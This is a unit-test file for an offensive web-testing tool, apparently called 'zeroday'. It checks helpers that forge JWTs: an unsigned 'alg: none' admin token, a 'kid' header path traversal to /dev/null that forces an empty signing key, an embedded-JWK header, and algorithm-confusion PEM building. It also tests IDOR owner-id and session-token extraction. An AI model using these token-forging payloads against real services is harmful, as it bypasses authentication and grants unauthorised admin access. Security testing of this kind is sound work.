"""Deterministic tests for the zeroday capability additions.

Pure-logic only: JWT forging helpers, algorithm-confusion key building, IDOR
owner-id extraction, and session token extraction. No network, no browser.
"""

from __future__ import annotations

import base64
import json

import pytest

from zeroday.attacks.access import (
    _b64url_decode,
    _b64url_encode,
    _jwt_sign,
    _jwt_unsigned,
    _pem_from_jwk,
)
from zeroday.attacks.authz import _owner_ids
from zeroday.session import _extract_token


# --------------------------------------------------------------------------- JWT


def test_jwt_unsigned_has_empty_signature_and_none_alg():
    tok = _jwt_unsigned({"alg": "none", "typ": "JWT"}, {"role": "admin"})
    parts = tok.split(".")
    assert len(parts) == 3
    assert parts[2] == ""  # empty signature
    header = json.loads(_b64url_decode(parts[0]))
    assert header["alg"] == "none"
    payload = json.loads(_b64url_decode(parts[1]))
    assert payload["role"] == "admin"


def test_jwt_sign_round_trips_payload():
    tok = _jwt_sign({"alg": "HS256", "typ": "JWT"}, {"sub": "1"}, "secret")
    parts = tok.split(".")
    assert len(parts) == 3 and parts[2] != ""
    payload = json.loads(_b64url_decode(parts[1]))
    assert payload["sub"] == "1"


def test_jwt_kid_header_is_signed_with_forced_key():
    # kid path-traversal attack: the token must carry the traversal `kid`
    # and verify against the empty key the traversal forces (/dev/null).
    tok = _jwt_sign({"alg": "HS256", "typ": "JWT", "kid": "../../../../../../dev/null"},
                    {"role": "admin"}, "")
    parts = tok.split(".")
    header = json.loads(_b64url_decode(parts[0]))
    assert header["kid"] == "../../../../../../dev/null"
    # Empty-secret HMAC-SHA256 over "<h>.<p>".
    import hashlib
    import hmac as hmac_mod
    expect = base64.urlsafe_b64encode(
        hmac_mod.new(b"", f"{parts[0]}.{parts[1]}".encode(), hashlib.sha256).digest()
    ).rstrip(b"=").decode()
    assert parts[2] == expect


def test_jwt_jwk_header_embeds_oct_key():
    embedded = "zeroday-embedded-jwk"
    tok = _jwt_sign({"alg": "HS256", "typ": "JWT",
                     "jwk": {"kty": "oct", "k": _b64url_encode(embedded.encode())}},
                    {"role": "admin"}, embedded)
    header = json.loads(_b64url_decode(tok.split(".")[0]))
    assert header["jwk"]["kty"] == "oct"
    assert base64.urlsafe_b64decode(header["jwk"]["k"] + "=" * (-len(header["jwk"]["k"]) % 4)) == embedded.encode()


def test_b64url_round_trip():
    raw = b"\xfb\xff\x00abc"
    assert _b64url_decode(_b64url_encode(raw)) == raw


def test_pem_from_jwk_produces_rsa_spki():
    # A tiny RSA modulus/exponent (base64url). 3 and 65537.
    n = _b64url_encode((3).to_bytes(1, "big"))
    e = _b64url_encode((65537).to_bytes(3, "big"))
    pem = _pem_from_jwk(n, e)
    assert pem is not None
    assert pem.startswith("-----BEGIN PUBLIC KEY-----")
    assert pem.strip().endswith("-----END PUBLIC KEY-----")
    # Should be decodable as base64 DER inside the PEM armor.
    body = "".join(pem.splitlines()[1:-1])
    der = base64.b64decode(body)
    assert der[0] == 0x30  # SEQUENCE (SPKI)


def test_pem_from_jwk_rejects_garbage():
    # Mixed valid/invalid base64 raises inside decode; the helper must swallow it.
    assert _pem_from_jwk("abc!def", "AQAB") is None
    # Degenerate but decodeable input must never raise.
    assert isinstance(_pem_from_jwk("", ""), str)


# --------------------------------------------------------------------------- IDOR


def test_owner_ids_extracts_numeric_owner_fields():
    body = '{"UserId": 1, "userId": 2, "owner_id": 3, "email": "x", "id": 42}'
    assert _owner_ids(body) == {1, 2, 3, 42}


def test_owner_ids_ignores_non_owner_ints():
    body = '{"quantity": 5, "price": 100}'
    assert _owner_ids(body) == set()


# --------------------------------------------------------------------------- session


def test_extract_token_finds_jwt_in_common_keys():
    tok = "a." + "b" * 8 + ".c"
    assert _extract_token({"token": tok}) == tok
    assert _extract_token({"accessToken": tok}) == tok
    assert _extract_token({"data": {"authentication": tok}}) == tok


def test_extract_token_requires_jwt_shape():
    assert _extract_token({"token": "not-a-jwt"}) is None
    assert _extract_token({"token": "a.b"}) is None  # missing 3rd segment
    assert _extract_token({"nope": "x"}) is None
